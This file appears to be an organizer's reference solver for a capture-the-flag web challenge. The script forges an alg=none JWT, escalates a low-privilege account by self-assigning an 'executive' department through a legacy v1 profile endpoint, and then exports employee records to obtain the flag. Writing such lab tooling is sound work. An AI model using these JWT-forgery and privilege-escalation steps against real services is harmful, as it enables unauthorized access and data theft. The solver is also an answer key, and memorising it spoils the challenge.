#!/usr/bin/env python3
"""
Shadow Office — Reference Solver (standard-library only)
==========================================================
Organizer/judge utility. Automates the intended solve path end-to-end
against a running instance, to verify the challenge is solvable (and stays
solvable) exactly as designed in SOLUTION.md.

No external dependencies — only Python 3's standard library (urllib,
json, base64). Nothing to `pip install`; just run it.

Usage:
    python3 solve.py http://localhost:3000

Exit code 0 + prints the flag on success. Non-zero on any unexpected
response, so this can be wired into CI / pre-event health checks.
"""

import sys
import json
import base64
import urllib.request
import urllib.error

SEED_USERNAME = "intern_alex"
SEED_PASSWORD = "Welcome2026!"


def banner(title):
    print(f"\n[*] {title}")
    print("-" * (len(title) + 4))


def decode_jwt_payload(token):
    """Decode (not verify) the payload segment of a JWT — just base64."""
    payload_b64 = token.split(".")[1]
    padding = "=" * (-len(payload_b64) % 4)
    raw = base64.urlsafe_b64decode(payload_b64 + padding)
    return json.loads(raw)


def http_request(url, method="GET", headers=None, json_body=None):
    """
    Minimal HTTP client built on urllib. Returns (status_code, parsed_json).
    Does not raise on non-2xx status codes — callers check status explicitly,
    same as the `requests` version this replaces.
    """
    data = None
    req_headers = dict(headers or {})

    if json_body is not None:
        data = json.dumps(json_body).encode("utf-8")
        req_headers["Content-Type"] = "application/json"

    req = urllib.request.Request(url, data=data, headers=req_headers, method=method)

    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            status = resp.getcode()
            body_bytes = resp.read()
    except urllib.error.HTTPError as e:
        # HTTPError is raised for 4xx/5xx — still a valid response, just
        # needs to be unwrapped the same way a 2xx would be.
        status = e.code
        body_bytes = e.read()
    except urllib.error.URLError as e:
        print(f"Could not reach {url}: {e}")
        sys.exit(1)

    text = body_bytes.decode("utf-8", errors="replace")
    try:
        parsed = json.loads(text) if text else {}
    except json.JSONDecodeError:
        parsed = {"_raw_text": text}

    return status, parsed


def login(base_url, username, password):
    status, body = http_request(
        f"{base_url}/api/v2/auth/login",
        method="POST",
        json_body={"username": username, "password": password},
    )
    assert status == 200, f"login failed: {status} {body}"
    return body


def main():
    if len(sys.argv) != 2:
        print(f"Usage: {sys.argv[0]} <base_url>")
        sys.exit(1)

    base_url = sys.argv[1].rstrip("/")

    # -----------------------------------------------------------------
    # Phase 1 — Recon: robots.txt -> hidden API docs page
    # -----------------------------------------------------------------
    banner("Phase 1: Recon (robots.txt -> API docs)")

    status, _ = http_request(f"{base_url}/robots.txt")
    assert status == 200, "robots.txt not reachable"

    # robots.txt is plain text, not JSON — fetch it raw to check contents.
    req = urllib.request.Request(f"{base_url}/robots.txt")
    with urllib.request.urlopen(req, timeout=10) as resp:
        robots_text = resp.read().decode("utf-8")
    assert "/api/v2/docs.html" in robots_text, "robots.txt does not disclose the docs path"
    print("robots.txt discloses: /api/v2/docs.html")

    status, _ = http_request(f"{base_url}/api/v2/docs.html")
    assert status == 200, "API docs page not reachable"

    req = urllib.request.Request(f"{base_url}/api/v2/docs.html")
    with urllib.request.urlopen(req, timeout=10) as resp:
        docs_text = resp.read().decode("utf-8")
    assert "/api/v1" in docs_text, "docs page does not mention the legacy v1 namespace"
    print("API docs page confirms a legacy /api/v1 namespace exists (deprecated, not removed).")

    # -----------------------------------------------------------------
    # Phase 2 — Baseline auth: log in as the low-privilege seed account
    # -----------------------------------------------------------------
    banner("Phase 2: Baseline login (low-privilege account)")

    auth1 = login(base_url, SEED_USERNAME, SEED_PASSWORD)
    token1 = auth1["token"]
    claims1 = decode_jwt_payload(token1)
    print(f"Logged in as {SEED_USERNAME}. JWT claims: {claims1}")
    assert claims1["department"] != "executive", "seed account should not start as executive"

    # -----------------------------------------------------------------
    # Phase 3 — Confirm the dead end: JWT alg attacks don't work
    # -----------------------------------------------------------------
    banner("Phase 3: Confirm JWT signature attacks are dead ends (sanity check)")

    none_header = base64.urlsafe_b64encode(
        json.dumps({"alg": "none", "typ": "JWT"}).encode()
    ).decode().rstrip("=")
    forged_claims = dict(claims1, department="executive")
    none_payload = base64.urlsafe_b64encode(
        json.dumps(forged_claims).encode()
    ).decode().rstrip("=")
    none_token = f"{none_header}.{none_payload}."

    status, body = http_request(
        f"{base_url}/api/v2/users/export",
        headers={"Authorization": f"Bearer {none_token}"},
    )
    assert status == 401, "alg=none should NOT work — if it does, the build is broken"
    print("alg=none forged token correctly rejected (401). Good — not the intended path.")

    # -----------------------------------------------------------------
    # Phase 4 — Confirm the export endpoint is currently locked
    # -----------------------------------------------------------------
    banner("Phase 4: Confirm /users/export is locked for our current department")

    status, body = http_request(
        f"{base_url}/api/v2/users/export",
        headers={"Authorization": f"Bearer {token1}"},
    )
    assert status == 403, "export should be 403 before privilege escalation"
    print(f"GET /api/v2/users/export -> {status} {body}")

    # -----------------------------------------------------------------
    # Phase 5 — Exploit the legacy v1 endpoint: self-assign department
    # -----------------------------------------------------------------
    banner("Phase 5: Exploit legacy /api/v1/profile/update")

    status, body = http_request(
        f"{base_url}/api/v1/profile/update",
        method="POST",
        headers={"Authorization": f"Bearer {token1}"},
        json_body={"department": "executive"},
    )
    assert status == 200, f"legacy update failed unexpectedly: {status} {body}"
    assert body["profile"]["department"] == "executive", "department was not updated"
    print("Legacy endpoint accepted the department change:")
    print(json.dumps(body, indent=2))

    # -----------------------------------------------------------------
    # Phase 6 — Re-login: mint a NEW token reflecting the change
    # -----------------------------------------------------------------
    banner("Phase 6: Re-login to mint a fresh token")

    auth2 = login(base_url, SEED_USERNAME, SEED_PASSWORD)
    token2 = auth2["token"]
    claims2 = decode_jwt_payload(token2)
    print(f"New JWT claims: {claims2}")
    assert claims2["department"] == "executive", "new token should now carry department=executive"
    assert claims2["role"] == "intern", "role should remain unchanged — confirms it's NOT role-based"
    print("Confirmed: department escalated, role unchanged. The check really is department-based.")

    # -----------------------------------------------------------------
    # Phase 7 — Export and extract the flag
    # -----------------------------------------------------------------
    banner("Phase 7: Export employee data and extract the flag")

    status, data = http_request(
        f"{base_url}/api/v2/users/export",
        headers={"Authorization": f"Bearer {token2}"},
    )
    assert status == 200, f"export should succeed now: {status} {data}"

    ceo = next((u for u in data["users"] if u.get("role") == "ceo"), None)
    assert ceo is not None, "CEO record not found in export"
    assert "password_hash" not in ceo, "password_hash leaked — unintended bug, should not happen"
    flag = ceo.get("flag")
    assert flag, "CEO record has no flag field"

    print(f"\n[+] FLAG: {flag}\n")
    return flag


if __name__ == "__main__":
    main()
